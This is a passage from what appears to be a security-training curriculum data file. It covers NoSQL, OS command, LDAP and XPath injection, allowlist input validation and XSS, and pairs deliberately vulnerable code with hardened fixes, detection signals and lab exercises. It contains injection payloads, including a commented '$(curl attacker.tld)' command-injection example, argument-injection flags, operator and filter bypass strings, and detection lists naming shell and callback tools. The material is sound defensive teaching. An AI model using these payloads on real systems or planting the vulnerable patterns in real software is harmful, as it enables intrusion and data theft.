    caveats: [
      {
        title: "Express query parser defaults differ between Express 4 and 5",
        detail:
          "Express 4 defaults to the `qs` extended parser, which turns `?filter[role][$ne]=guest` into nested objects even when no JSON body exists. Express 5 switched the default to `simple` (`node:querystring`), which no longer builds nested objects but still returns arrays for repeated keys. Pin `app.set('query parser', 'simple')` explicitly and validate query schemas; JSON bodies remain injectable in both versions.",
        example:
          "Sharing middleware across Express versions without explicitly pinning `query parser` to `simple` and validating query types leaves object or array coercion open.",
      },
      {
        title: "Mongoose cast errors are only a partial accident, not a security boundary",
        detail:
          "Mongoose throws CastError on String schema fields when given an object, but Mixed fields, raw MongoDB driver calls, and dynamic aggregation pipelines ($match) remain directly injectable.",
        example:
          "A `Schema.Types.Mixed` field or raw aggregation `$match` stage accepts arbitrary operator objects silently where a typed `String` field would throw `CastError`.",
      },
      {
        title: "Projection and $set mass-assignment intersect with NoSQL injection",
        detail:
          "Passing req.body directly into updateOne(..., { $set: req.body }) or projection objects lets attackers overwrite privileged fields or leak hashed passwords.",
        example:
          "Passing `req.body` directly into `$set` lets callers modify privileged role or verification fields unless writable fields are allowlisted through a DTO.",
      },
    ],
    edgeCases: [
      {
        title: "Regular Expression Denial of Service (ReDoS) via $regex",
        scenario:
          "An attacker submits {\"$regex\": \"^(a+)+$\"} against a large collection, locking database worker threads and degrading service availability.",
        mitigation:
          "Disable $regex on unvalidated user fields; if regex search is required, escape metacharacters or enforce strict query timeouts (maxTimeMS) and string-only validation.",
        example:
          "An unvalidated backtracking pattern passed to `$regex` can stall database worker threads unless regex operators are disabled and `maxTimeMS` bounds execution.",
      },
      {
        title: "Blind Extraction via Aggregation $expr or $lookup",
        scenario:
          "Even when top-level $ keys are stripped, user-supplied JSON structures inside dynamic filter builders reach an aggregation $match or $project stage.",
        mitigation:
          "Never merge client JSON keys into filter ASTs; map approved filter fields explicitly from a strict DTO schema.",
        example:
          "Stripping top-level `$` keys alone fails when nested client JSON objects are merged into an aggregation `$match` stage instead of mapped from an explicit schema.",
      },
      {
        title: "Non-MongoDB Query DSL Injection (Elasticsearch / CouchDB)",
        scenario:
          "A search endpoint forwards user input into an Elasticsearch query_string or Painless script payload, allowing wildcard dumps or script execution.",
        mitigation:
          "Use parameterized match/term queries (never query_string on raw user text) and disable dynamic scripting where not needed.",
        example:
          "Forwarding raw user search text into an Elasticsearch `query_string` clause exposes DSL syntax; using structured `match` or `term` queries keeps input inert.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy access logs",
        signal:
          "Query strings containing `[$` (for example `password[$ne]=`) or JSON bodies with keys starting with `$` (`$ne`, `$gt`, `$regex`, `$where`, `$expr`) on auth, reset, or search routes. Few legitimate clients send `$`-prefixed keys, so alert on the first occurrence per source IP.",
        example:
          "Edge telemetry alerts when request bodies or query strings on auth routes contain `$`-prefixed operator keys.",
      },
      {
        source: "MongoDB profiler / slow query log (db.setProfilingLevel(1))",
        signal:
          "Queries on credential or token fields (`password`, `resetToken`, `apiKey`) whose filter shape contains `$regex`, `$ne`, or `$gt` instead of a plain equality, and any `$where` or `$function` execution from the application user. Also `maxTimeMS` expirations clustered on one collection (ReDoS).",
        example:
          "Profiler telemetry flags non-equality filter shapes on credential fields or clustered `maxTimeMS` timeout events on a user collection.",
      },
      {
        source: "Application authentication logs",
        signal:
          "A single account receiving hundreds of reset-verification attempts with varying token values, or a login success with no prior failed attempts from a client that sent a non-string password field. Threshold example: more than 30 reset verifications per account per 10 minutes.",
        example:
          "Auth audit telemetry alerts when one account exceeds the `POST /api/auth/verify-reset` rate threshold.",
      },
      {
        source: "APM / application error telemetry",
        signal:
          "Spikes of Mongoose `CastError` or Zod validation failures where the expected type was `string` and the received type was `object`. These indicate operator-injection probing. False positive: buggy clients sending nested objects after an API change.",
        example:
          "Application telemetry surfaces a spike in `CastError` or Zod type-mismatch failures where `object` arrived instead of `string`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Exploit operator injection and $regex token extraction in OWASP Juice Shop (`docker run -p 3000:3000 bkimminich/juice-shop`) or PortSwigger NoSQL Injection labs, then patch a local Express + MongoDB (`mongo:8` image) reset route with Zod, `$eq`, and hashed tokens.",
      tools: ["Burp Suite", "NoSQLMap", "MongoDB Compass / mongosh", "Zod"],
      verificationSteps: [
        "Bypass login or extract a hidden token field using $ne and $regex payloads over JSON and qs-encoded parameters.",
        "Verify that sending {\"$gt\": \"\"} after hardening returns HTTP 400 from schema validation without touching MongoDB (profiler shows no query).",
        "Re-run the $regex prefix script against the hardened route and confirm every request returns the same 400/401 status and body size.",
        "Confirm server-side $where scripting is disabled in mongod configuration (security.javascriptEnabled: false if unused) by running a `$where` query and observing the error.",
        "Confirm the WAF rule on `$`-prefixed keys fired during the attack run.",
      ],
    },
    relatedIds: [1, 2, 5, 19, 25],
  },
  {
    id: 4,
    slug: "04-command-ldap-xpath-injection",
    stageId: 1,
    title: "OS Command, LDAP & XPath Injection",
    type: "Offensive",
    difficulty: "Intermediate",
    summary:
      "Send shell metacharacters, CLI flags, LDAP filter syntax, or XML path predicates into OS, LDAP (Lightweight Directory Access Protocol), or XPath interpreters to run commands or change lookups.",
    mentalModel:
      "Backend interpreters such as /bin/sh, an LDAP directory server, or an XPath engine all read grammar from strings. When user input reaches a command line, search filter, or predicate without clean separation, attacker syntax breaks out of the argument or literal value.",
    instantExamples: {
      small:
        "Passing an unvalidated hostname into `subprocess.check_output(..., shell=True)` exposes shell parsing; calling an in-process library like `dnspython` removes the shell boundary.",
      tricky:
        "Even with `shell=False`, passing untrusted input directly into an argv list lets leading-dash values act as dangerous CLI options unless `--` and strict allowlists are enforced.",
    },
    standards: [
      "OWASP Top 10:2025 A05 (Injection)",
      "OWASP ASVS 5.0 V1.2.5 (OS Command) / V1.2.6 (LDAP) / V1.2.7 (XPath)",
      "CWE-78 (OS Command Injection) / CWE-88 (Argument Injection)",
      "CWE-90 (LDAP Injection) / CWE-643 (XPath Injection)",
      "MITRE ATT&CK T1190 / T1059 (Command and Scripting Interpreter)",
    ],
    subtopics: [
      {
        title: "OS Command Injection & Shell Metacharacters",
        explanation:
          "Invoking /bin/sh or cmd.exe with concatenated strings lets attackers append commands using ;, &&, |, backticks, $(), newlines, or $IFS when spaces are filtered.",
        keyMechanism:
          "Eliminate shell invocation altogether via execve-style array APIs (execFile, subprocess.run(..., shell=False)).",
        example:
          "Invoking a shell merges command grammar and arguments into one string; switching to an in-process API or `shell=False` argv array removes shell interpretation.",
      },
      {
        title: "Argument Injection (Flag Abuse Without a Shell)",
        explanation:
          "Even with shell=False, passing user input directly as an argument to tools like git, curl, tar, ssh, or find allows attackers to inject leading-dash flags (e.g., --checkpoint-action=exec=sh payload.sh) that achieve code execution.",
        keyMechanism:
          "Insert the POSIX end-of-options marker (--) before positional arguments and validate against strict allowlists.",
        example:
          "Without an end-of-options `--` marker and anchored regex validation, a user string starting with `-` can activate risky flags in tools like `git` or `tar`.",
      },
      {
        title: "LDAP Filter & Distinguished Name (DN) Injection",
        explanation:
          "Concatenating input into LDAP filters such as (&(uid=INPUT)(status=active)) lets *)(objectClass=*)) bypass filters or enumerate directory attributes via blind wildcard probing.",
        keyMechanism:
          "Apply RFC 4515 filter escaping (`*` -> `\\2a`, `(` -> `\\28`, `)` -> `\\29`, `\\` -> `\\5c`, NUL -> `\\00`) separately from RFC 4514 DN escaping. Library helpers: python-ldap `ldap.filter.escape_filter_chars()` and `ldap.dn.escape_dn_chars()`, Java Spring LDAP `LdapEncoder.filterEncode()`.",
        example:
          "Applying `escape_filter_chars()` for LDAP search filters and `escape_dn_chars()` for Distinguished Names stops untrusted metacharacters from altering directory queries.",
      },
      {
        title: "XPath Injection & Blind Tree Enumeration",
        explanation:
          "Building XPath expressions via string concatenation (' or '1'='1) bypasses XML-backed authentication or extracts the entire XML document via substring() boolean probing.",
        keyMechanism:
          "Use precompiled XPath with variables (Java `XPath.setXPathVariableResolver()` and `$name` in the expression, lxml `tree.xpath('//user[@name=$n]', n=value)`) instead of string concatenation.",
        example:
          "Binding inputs via precompiled XPath variables (such as `lxml` `$n` parameters) ensures quotes and boolean operators remain literal values.",
      },
      {
        title: "Blind and Out-of-Band Command Injection Confirmation",
        explanation:
          "Most real command injection is blind: the output never returns to the client because the command runs in a worker or its stdout is discarded. Testers confirm it with time delays or with a DNS lookup to an OAST domain they control, using benign commands only.",
        keyMechanism:
          "Compare baseline latency against a `sleep 5` probe, or trigger `nslookup <unique-id>.oast.example` and check the OAST listener. In labs, redirect output to a readable static path to confirm.",
        example:
          "Because async workers drop `stdout`, pair `shell=False` removal with egress `DNS` and process-spawn telemetry.",
      },
    ],
    practicalExample: {
      title: "Eliminating Shell and Argument Injection in a Diagnostics Endpoint",
      scenario:
        "A network diagnostics API runs ping or git ls-remote on a user-supplied hostname/repository target.",
      vulnerableOrAttack: {
        language: "python",
        filename: "diag.vulnerable.py",
        code: `import subprocess
from flask import Flask, request

app = Flask(__name__)

@app.get("/api/dns-check")
def dns_check():
    host = request.args.get("host", "")
    # Vulnerable: shell=True passes the full string to /bin/sh
    # Exploit: ?host=example.com;id>/tmp/pwned or $(curl attacker.tld)
    output = subprocess.check_output(f"dig +short {host}", shell=True, text=True)
    return {"result": output}`,
        annotation:
          "Using shell=True invokes /bin/sh, allowing command separators (;, &&, $(), newlines) to spawn arbitrary OS commands.",
      },
      hardenedOrDefense: {
        language: "python",
        filename: "diag.safe.py",
        code: `import re

import dns.exception
import dns.resolver
from flask import Flask, abort, request

app = Flask(__name__)
# Anchored RFC 1123 hostname allowlist: labels cannot start with "-"
HOSTNAME_RE = re.compile(r"^(?=.{1,253}$)(?!-)[A-Za-z0-9-]{1,63}(\\.(?!-)[A-Za-z0-9-]{1,63})*$")

@app.get("/api/dns-check")
def dns_check():
    host = request.args.get("host", "")
    if not HOSTNAME_RE.fullmatch(host):
        abort(400, "Invalid hostname")

    # Safe: no shell and no external binary; dnspython resolves in-process
    try:
        answer = dns.resolver.resolve(host, "A", lifetime=3)
    except (dns.resolver.NXDOMAIN, dns.resolver.NoAnswer):
        return {"result": []}
    except dns.exception.DNSException:
        abort(502, "Lookup failed")
    return {"result": [r.to_text() for r in answer]}

# If a binary is unavoidable: subprocess.run(["tool", "--", host], shell=False, timeout=3)
# "--" ends option parsing only for getopt-style tools; verify per binary.`,
        annotation:
          "The anchored hostname allowlist rejects every shell metacharacter and any leading dash. Replacing the `dig` subprocess with the in-process dnspython resolver removes both the shell and the argument-injection surface. If a binary must be called, use an argv list with `shell=False`, `--` (for getopt-style tools), and a timeout.",
      },
      walkthrough: [
        "Probe shell-backed parameters with non-destructive timing or OAST payloads (; sleep 5 #, | nslookup <id>.oast.site).",
        "If spaces or semicolons are blocked, test ${IFS}, newline (%0a), or CLI flag injection (--upload-pack=..., -oProxyCommand=...).",
        "For LDAP and XPath endpoints, send wildcard (*) or unbalanced parenthesis )( payloads to detect filter syntax errors or broad matches.",
        "Remediate by replacing shell wrappers with native libraries (e.g., dnspython) or shell=False + '--' + strict regex allowlists.",
      ],
    },
    caveats: [
      {
        title: "shell=False does not stop Argument Injection",
        detail:
          "Many security scanners mark subprocess.run([cmd, user_arg], shell=False) as safe, yet binaries like curl (-K, -o), tar (--checkpoint-action), git (-c), and ssh (-oProxyCommand) execute arbitrary files or commands purely from flags.",
        example:
          "A static scan may mark `subprocess.run([bin, userArg], shell=False)` clean while a leading-dash argument still alters the binary's behavior.",
      },
      {
        title: "LDAP requires different escaping for DNs vs. Search Filters",
        detail:
          "Using RFC 4514 DN escaping inside an LDAP search filter fails to neutralize * or parentheses, while RFC 4515 filter escaping fails to neutralize commas and equals signs in Distinguished Names.",
        example:
          "Applying RFC 4514 `escape_dn_chars()` inside an LDAP search filter leaves filter metacharacters unescaped; use `escape_filter_chars()`.",
      },
      {
        title: "Blind OS command injection rarely returns stdout",
        detail:
          "Asynchronous workers (image conversion, webhook processors, PDF builders) execute commands without returning terminal output; detection requires OAST DNS/HTTP callbacks or output redirection into an accessible static path.",
        example:
          "Background PDF or webhook workers suppress `stdout`, making egress firewall blocks and runtime `execve` alerts essential.",
      },
    ],
    edgeCases: [
      {
        title: "Windows cmd.exe Quoting Differentials",
        scenario:
          "On Windows, CreateProcess passes a single concatenated command-line string rather than an argv array, allowing caret (^) escapes or %ENV% expansion if arguments are improperly quoted.",
        mitigation:
          "Validate inputs strictly against positive allowlists before passing arguments to Windows APIs and prefer native OS/language libraries over spawning external binaries. Never spawn `.bat`/`.cmd` files with user arguments: argv escaping does not apply to cmd.exe parsing (the BatBadBut class, e.g. CVE-2024-24576 in Rust `std::process::Command`), so patch runtimes and avoid batch wrappers.",
        example:
          "Spawning `.bat` or `.cmd` wrappers on Windows passes arguments through `cmd.exe` parsing even with argv APIs; invoke native libraries or executables directly.",
      },
      {
        title: "Blind LDAP Attribute Enumeration",
        scenario:
          "A corporate directory search reflects only 'User found' or 'No results', allowing an attacker to inject (description=a*), (description=b*) to exfiltrate sensitive directory notes.",
        mitigation:
          "Escape all user values with RFC 4515 hex encoding (\\2a for *, \\28 for (, \\29 for )) and restrict queryable attributes on the directory bind account.",
        example:
          "Binary found/not-found directory replies leak attributes unless `escape_filter_chars()` and read-restricted bind ACLs are enforced.",
      },
      {
        title: "XPath 2.0 External URI Retrieval",
        scenario:
          "Modern XPath 2.0/3.0 engines expose doc() and unparsed-text() functions, turning XPath injection into SSRF or local file disclosure.",
        mitigation:
          "Use parameterized XPath bindings, restrict external entity/URI resolvers, and avoid storing secrets inside queryable XML documents.",
        example:
          "Enabling external URI functions like `doc()` in XPath 2.0 exposes internal fetches unless variable bindings and URI resolver restrictions are set.",
      },
      {
        title: "LDAP Unauthenticated Bind With Empty Password",
        scenario:
          "A login form validates credentials by binding as the user DN with the submitted password. RFC 4513 defines a bind with a DN and an empty password as an unauthenticated bind, and many servers report success, so an empty password logs in as any user.",
        mitigation:
          "Reject empty or whitespace-only passwords before the bind call, disable unauthenticated binds on the directory (for example OpenLDAP `disallow bind_anon` plus `require authc`), and escape the username with RFC 4514 DN rules.",
        example:
          "Passing an empty password to `bind()` succeeds on permissive directories unless blank passwords are rejected and `disallow bind_anon` is set.",
      },
    ],
    detection: [
      {
        source: "EDR process telemetry / Sysmon Event ID 1",
        signal:
          "Web server or app runtime processes (`node`, `python`, `java`, `php-fpm`, `w3wp.exe`) spawning shells or recon binaries (`sh -c`, `bash`, `cmd.exe /c`, `powershell`, `id`, `whoami`, `curl`, `nslookup`). Baseline legitimate children such as ImageMagick or git first, then alert on anything new.",
        example:
          "Endpoint telemetry alerts when a web runtime (`node`, `python`, `java`) spawns an unexpected shell child process.",
      },
      {
        source: "Linux auditd execve / Falco / Tetragon",
        signal:
          "`execve` events with `uid=www-data` (or the service UID) where the argv contains `;`, `|`, `$(`, backticks, or option-shaped values such as `--checkpoint-action` or `-oProxyCommand`. Falco rule example: spawned process in container with parent in the web tier and proc.name in a shell list.",
        example:
          "Runtime container telemetry flags an `execve` call under the web-service UID invoking a shell binary or unexpected option flags.",
      },
      {
        source: "LDAP server access logs (OpenLDAP `stats` loglevel, AD Event 1644)",
        signal:
          "Search filters from the application bind account containing unbalanced parentheses, `*)(`, or `objectClass=*` on login paths, or one client issuing hundreds of prefix wildcard searches on one attribute (blind enumeration). Also binds with empty passwords.",
        example:
          "Directory audit telemetry flags malformed search filters, high-rate wildcard queries, or empty-password `bind` calls from the app account.",
      },
      {
        source: "DNS resolver / egress firewall logs",
        signal:
          "Application servers resolving random-looking subdomains of OAST domains (`*.oast.*`, `*.interact.sh`, `*.burpcollaborator.net`) or new external domains. Pentest traffic is a common false positive, so tag authorized test windows.",
        example:
          "Egress `DNS` telemetry alerts when an application host resolves an unrecognized external callback domain.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger OS Command Injection labs (simple, time-blind, output redirection, OAST), run DVWA locally (`docker run -p 8080:80 vulnerables/web-dvwa`) for the Command Injection module, and build a harness demonstrating tar/git argument injection even with shell=False. Add a local OpenLDAP container (`osixia/openldap`) for filter-injection tests.",
      tools: ["Burp Suite", "Commix", "Interactsh / Burp Collaborator", "Semgrep", "OpenLDAP (Docker)"],
      verificationSteps: [
        "Trigger an out-of-band DNS callback from a blind OS command injection target in the lab.",
        "Demonstrate CLI flag injection against an unguarded subprocess call with shell=False, then show the anchored allowlist plus `--` blocking it.",
        "Verify LDAP filter inputs escape `( ) * \\` and NUL bytes into RFC 4515 hex sequences, and that `*)(uid=*` returns no extra entries.",
        "Send `example.com;id` and `-h` to the hardened endpoint and confirm HTTP 400 with no child process in `ps` or auditd output.",
        "Confirm the EDR or auditd rule recorded the shell spawn during the vulnerable run and nothing during the hardened run.",
      ],
    },
    relatedIds: [1, 5, 15, 17, 81],
  },
  {
    id: 5,
    slug: "05-positive-allowlist-input-validation",
    stageId: 1,
    title: "Positive Allowlist Input Validation",
    type: "Defensive",
    difficulty: "Foundation",
    summary:
      "Check every untrusted input on the server against strict positive rules: exact types, bounds, allowed values, and canonical formats. Do not rely on blocklists.",
    mentalModel:
      "Blocklists fail because parsers and encodings are complex: blocking '<script>' or '../' means chasing every bypass forever. Allowlists do the opposite. Define the small set of characters, types, ranges, and formats valid for the domain, then reject everything else before processing.",
    instantExamples: {
      small:
        "Validating `region` with `z.enum([\"us-east\", \"eu-central\", \"ap-south\"])` and `limit` with `z.number().int().min(1).max(200)` rejects invalid types and bounds at ingress.",
      tricky:
        "Stripping disallowed substrings with `.replace()` fails on nested sequences or alternate encodings, whereas normalizing once and enforcing a strict allowlist regex rejects bad input cleanly.",
    },
    standards: [
      "OWASP ASVS 5.0 V2.2 (Input Validation)",
      "OWASP Top 10:2025 A05 (Injection) / A06 (Insecure Design)",
      "CWE-20 (Improper Input Validation)",
      "CWE-184 (Incomplete List of Disallowed Inputs)",
    ],
    subtopics: [
      {
        title: "Syntactic vs. Semantic Validation",
        explanation:
          "Syntactic validation enforces structural format (valid UUIDv4, RFC-compliant email length, positive integer), while semantic validation checks business rules (quantity <= stock, endDate > startDate, currency matches tenant config).",
        keyMechanism:
          "Validate structure at the API edge with strict schemas, then enforce business invariants inside the domain service.",
        example:
          "Syntactic validation confirms `quantity` is a positive integer at the API edge, while semantic validation verifies `quantity <= availableStock` inside the order service.",
      },
      {
        title: "Canonicalization Before Validation",
        explanation:
          "Inputs must be decoded, Unicode-normalized (NFC/NFKC as appropriate), and path-resolved to their canonical form once before any allowlist check runs so encoded equivalents cannot slip past.",
        keyMechanism:
          "Decode once, normalize consistently, validate against the allowlist, and pass the validated canonical value downstream.",
        example:
          "Calling `s.normalize(\"NFC\")` after a length cap and before regex matching ensures visually identical Unicode sequences are validated consistently.",
      },
      {
        title: "Strict Type, Bound, and Unknown-Key Rejection",
        explanation:
          "Schemas must enforce primitive types (rejecting arrays/objects where strings are expected), bounded lengths/numeric ranges, and strip or reject unexpected JSON properties.",
        keyMechanism:
          "Configure strict schemas (e.g., Zod .strict(), Pydantic extra='forbid') to eliminate type confusion and mass assignment.",
        example:
          "Using `z.strictObject()` rejects unexpected extra JSON keys like `isAdmin` and non-string values before business logic inspects the payload.",
      },
      {
        title: "Why Input Validation Is Defense-in-Depth, Not a Solo Fix",
        explanation:
          "Valid business strings (such as the surname O'Brien or a math formula containing '<') must still be accepted by many apps, meaning parameterization and output encoding remain mandatory downstream.",
        keyMechanism:
          "Pair allowlist validation at ingress with sink-specific defenses (bound SQL, context encoding) at egress.",
        example:
          "Valid strings containing apostrophes or `<` must pass validation, so downstream `$1` SQL binding and HTML encoding stay mandatory.",
      },
    ],
    practicalExample: {
      title: "Replacing Fragile Denylist Sanitization with Strict Canonical Allowlist Validation",
      scenario:
        "A document export API accepts a tenant region, page size, and filename prefix; a legacy regex denylist failed to block path traversal and type confusion.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "export-validate.vulnerable.ts",
        code: `export function parseExportParams(body: any) {
  // Flawed denylist: bypassed by URL encoding (%2e%2e%2f), backslashes, or non-string objects
  const prefix = String(body.prefix ?? "report").replace("../", "").replace("<script>", "");
  const limit = Number(body.limit ?? 50); // NaN or 999999999 passes unchecked
  const region = body.region || "us-east";
  return { prefix, limit, region };
}`,
        annotation:
          "String-replacement denylists break on nested sequences (....//), alternate separators, and non-string payloads, while Number() accepts NaN and unbounded values.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "export-validate.safe.ts",
        code: `import { z } from "zod";

const ExportRequestSchema = z.strictObject({
  prefix: z
    .string()
    .max(128)
    .transform((s) => s.normalize("NFC"))
    .pipe(z.string().regex(/^[a-zA-Z0-9_-]{1,40}$/)),
  limit: z.number().int().min(1).max(200),
  region: z.enum(["us-east", "eu-central", "ap-south"]),
});

export function parseExportParams(rawBody: unknown) {
  const result = ExportRequestSchema.safeParse(rawBody);
  if (!result.success) {
    throw new Error("ValidationError: invalid export parameters");
  }
  return result.data;
}`,
        annotation:
          "Zod caps length before NFC normalization, enforces strict character allowlists, integer bounds, finite enums, and `strictObject` rejection of unexpected keys.",
      },
      walkthrough: [
        "Identify every trust boundary crossing (HTTP query/body/headers, webhooks, uploaded filenames, message queue events).",
        "Canonicalize encoding and Unicode representation once before evaluating validation rules.",
        "Apply strict positive schemas defining exact primitive types, enums, min/max lengths, numeric bounds, and anchored regexes (^...$).",
        "Reject invalid inputs cleanly with HTTP 400/422 and never attempt to 'repair' malicious strings by stripping substrings.",
      ],
    },
    caveats: [
      {
        title: "Do not silently mutate bad input with .replace() sanitization",
        detail:
          "Replacing '../' with '' turns '....//' into '../'. Always reject invalid input outright instead of stripping forbidden characters.",
        example:
          "A single-pass `.replace()` scrubber can collapse nested characters into a disallowed sequence, whereas rejecting non-matching input with HTTP `400` fails closed.",
      },
      {
        title: "Unanchored or catastrophic regexes introduce ReDoS",
        detail:
          "Forgetting ^ and $ anchors lets payloads pass after matching a prefix, while nested quantifiers like ([a-z]+)+ allow attackers to freeze the event loop with a 30-character string.",
        example:
          "Omitting `^` and `$` anchors allows trailing data past a prefix check, and nested quantifiers can stall the event loop on short crafted strings.",
      },
      {
        title: "Client-side validation is purely UX, never security",
        detail:
          "HTML5 pattern attributes and browser Zod checks can be bypassed with a single curl request; every schema must run authoritatively on the server.",
        example:
          "An HTML `maxlength` or browser form rule is skipped by direct API requests unless the exact same schema runs on the server.",
      },
    ],
    edgeCases: [
      {
        title: "Unicode Normalization Smuggling (NFKC / Best-Fit Mapping)",
        scenario:
          "An attacker submits full-width Unicode characters (\\uFF1Cscript\\uFF1E or \\uFF0F). Validation passes before a downstream legacy library normalizes NFKC into ASCII '<script>' or '/'.",
        mitigation:
          "Normalize Unicode explicitly (NFC or NFKC matching downstream behavior) before running allowlist validation, and reject non-ASCII where only ASCII identifiers are expected.",
        example:
          "Full-width Unicode characters pass naive ASCII checks before downstream `NFKC` folding; normalize with `s.normalize(\"NFC\")` and enforce ASCII regexes.",
      },
      {
        title: "HTTP Parameter Pollution (String vs. Array Coercion)",
        scenario:
          "Sending ?role=viewer&role=admin causes Express to parse req.query.role as ['viewer', 'admin']. A naive validator checks role[0] while the handler reads role[1] or joins them.",
        mitigation:
          "Explicitly check typeof === 'string' (or Zod z.string()) at the controller boundary so duplicate parameters are rejected.",
        example:
          "Duplicate query keys for one parameter coerce into an array in Express, causing inconsistent checks unless `typeof === \"string\"` is enforced.",
      },
      {
        title: "Double-Decoding Discrepancy",
        scenario:
          "An API gateway validates a URL-decoded parameter, but the backend service calls decodeURIComponent() a second time, turning %252e%252e into '..'.",
        mitigation:
          "Ensure each component decodes exactly once at ingress and rejects unexpected percent-encoded sequences inside already-decoded fields.",
        example:
          "Calling `decodeURIComponent()` again in a backend service after the API gateway already decoded the path reintroduces encoded traversal sequences.",
      },
    ],
    detection: [
      {
        source: "API gateway / WAF logs",
        signal:
          "Spikes in HTTP 400/422 validation failures or repeated type/encoding anomalies from one client indicating schema probing.",
        example:
          "Gateway metrics alert on a sharp spike in HTTP `400` or `422` schema-validation rejections from a single client IP.",
      },
      {
        source: "Application validation telemetry",
        signal:
          "Elevated rejection counts for unknown JSON keys, oversized fields, or duplicate query parameter arrays on sensitive endpoints.",
        example:
          "Validation telemetry alerts on repeated `z.strictObject()` unknown-key rejections or array-coerced `req.query` parameters.",
      },
      {
        source: "CI / SAST pipeline logs",
        signal:
          "Static checks flagging denylist `.replace()` sanitization, unanchored validation regexes, or unvalidated `req.body`/`req.query` access.",
        example:
          "CI static analysis blocks merges that add unanchored validation regexes or raw `req.body` usage without schema parsing.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Audit a local Express or FastAPI endpoint on `localhost` for missing bounds, missing type checks, and denylist regexes; replace them with strict Zod or Pydantic schemas and write negative fuzz tests.",
      tools: ["Zod / Pydantic", "ffuf", "Semgrep", "Jest / Vitest"],
      verificationSteps: [
        "Send unexpected JSON types (arrays, nested objects, null, NaN, Infinity) to every field on `localhost` and confirm uniform HTTP 400/422 responses.",
        "Submit unknown extra JSON keys and oversized strings (>128 chars) and verify rejection occurs before normalization or business logic.",
        "Test Unicode full-width homoglyphs and double-URL-encoded inputs to verify canonicalization occurs prior to allowlist matching.",
        "Benchmark validation regexes against 10KB adversarial inputs to confirm linear-time execution without ReDoS.",
      ],
    },
    relatedIds: [2, 7, 16, 25],
  },
  {
    id: 6,
    slug: "06-cross-site-scripting-xss",
    stageId: 1,
    title: "Cross-Site Scripting (Reflected, Stored & DOM-Based XSS)",
    type: "Offensive",
    difficulty: "Foundation",
    summary:
      "Put attacker JavaScript into victim browsers to hijack logged-in actions, steal tokens or page data, and bypass Cross-Site Request Forgery (CSRF) protections.",
    mentalModel:
      "The browser trusts any script running inside an origin under the Same-Origin Policy (SOP). When untrusted input lands in an HTML, attribute, URL, or JavaScript sink without the right escaping, the browser runs the payload with full privileges of that origin.",
    instantExamples: {
      small:
        "Assigning a URL query parameter to `el.innerHTML` executes embedded markup in the page origin; using `el.textContent` keeps the value as plain text.",
      tricky:
        "Even in frameworks that auto-escape JSX text, binding an unvalidated user URL to `<a href={url}>` allows unsafe protocol execution unless the scheme is restricted to `https:` or `http:`.",
    },
    standards: [
      "OWASP Top 10:2025 A05 (Injection)",
      "OWASP ASVS 5.0 V1.2 (Encoding & Injection Prevention)",
      "CWE-79 (Cross-site Scripting)",
      "MITRE ATT&CK T1189 / T1059",
    ],
    subtopics: [
      {
        title: "Reflected XSS",
        explanation:
          "Malicious input sent in a single request (URL query, path, or header) is echoed immediately into the server-rendered HTML response without context-aware encoding, executing when a victim clicks a crafted link.",
        keyMechanism:
          "Identify reflected parameters in HTML bodies, attributes, or inline <script> blocks and test context breakout characters.",
        example:
          "Echoing `req.query.q` directly into HTML allows same-origin script execution; auto-escaping templates (`JSX`, `html/template`) render it inert.",
      },
      {
        title: "Stored & Blind XSS",
        explanation:
          "Payloads are persisted in a database (profile bios, support tickets, logs) and execute later inside every user or internal administrator browser that renders that record.",
        keyMechanism:
          "Plant out-of-band OAST callbacks (e.g., fetching an external script) in fields viewed asynchronously by internal staff.",
        example:
          "Persisted input rendered without escaping executes inside admin viewers; apply render-time encoding plus `Content-Security-Policy` on internal consoles.",
      },
      {
        title: "DOM-Based XSS (Sources to Sinks)",
        explanation:
          "Client-side JavaScript reads untrusted DOM sources (location.search, location.hash, document.referrer, window.postMessage) and passes them directly into dangerous execution sinks (innerHTML, insertAdjacentHTML, eval, location.href).",
        keyMechanism:
          "Trace data flow entirely in browser JavaScript without the payload ever reaching the server's HTTP response body.",
        example:
          "Reading `location.search` into `innerHTML` executes markup purely on the client without touching server templates; replacing HTML sinks with `textContent` closes the flow.",
      },
      {
        title: "URI Scheme & Gadget Abuse (javascript: URLs)",
        explanation:
          "Even when <script> tags are escaped or blocked by modern JSX frameworks, binding untrusted strings into <a href>, <iframe src>, or window.open() allows javascript: URI execution on click or navigation.",
        keyMechanism:
          "Unvalidated `href` or navigation bindings allow `javascript:` schemes to execute in the document origin on user interaction.",
        example:
          "Parsing dynamic navigation links with `new URL(raw, origin)` and allowing only `https:` or `http:` blocks executable URI schemes in `href` bindings.",
      },
    ],
    practicalExample: {
      title: "DOM-Based XSS via Unsanitized Search Highlight and Link Sink",
      scenario:
        "A client-side help portal reads a query parameter to render a search banner using innerHTML and renders a 'Return' link directly from ?next=.",
      vulnerableOrAttack: {
        language: "javascript",
        filename: "search-banner.vulnerable.js",
        code: `const params = new URLSearchParams(window.location.search);
const term = params.get("q") || "";
const nextUrl = params.get("next") || "/";

// Sink 1: DOM XSS via innerHTML (<img src=x onerror=...>)
document.getElementById("banner").innerHTML = "Results for: " + term;

// Sink 2: javascript: URI execution when clicked
document.getElementById("back-link").setAttribute("href", nextUrl);

// Vulnerable when query params carry HTML markup into innerHTML or a javascript: scheme into href`,
        annotation:
          "Passing URL parameters straight to innerHTML and href executes inline event handlers immediately and javascript: payloads on click.",
      },
      hardenedOrDefense: {
        language: "javascript",
        filename: "search-banner.safe.js",
        code: `const params = new URLSearchParams(window.location.search);
const term = params.get("q") || "";
const rawNext = params.get("next") || "/";

// Safe Sink 1: textContent treats all markup as inert plain text
document.getElementById("banner").textContent = "Results for: " + term;

// Safe Sink 2: Allowlist URL protocol and enforce relative/https origins
const linkEl = document.getElementById("back-link");
try {
  const parsed = new URL(rawNext, window.location.origin);
  if (parsed.origin === window.location.origin && (parsed.protocol === "https:" || parsed.protocol === "http:")) {
    linkEl.setAttribute("href", parsed.pathname + parsed.search + parsed.hash);
  } else {
    linkEl.setAttribute("href", "/");
  }
} catch {
  linkEl.setAttribute("href", "/");
}`,
        annotation:
          "Using textContent prevents HTML parsing entirely, and parsing nextUrl against window.location.origin rejects javascript: and data: schemes.",
      },
      walkthrough: [
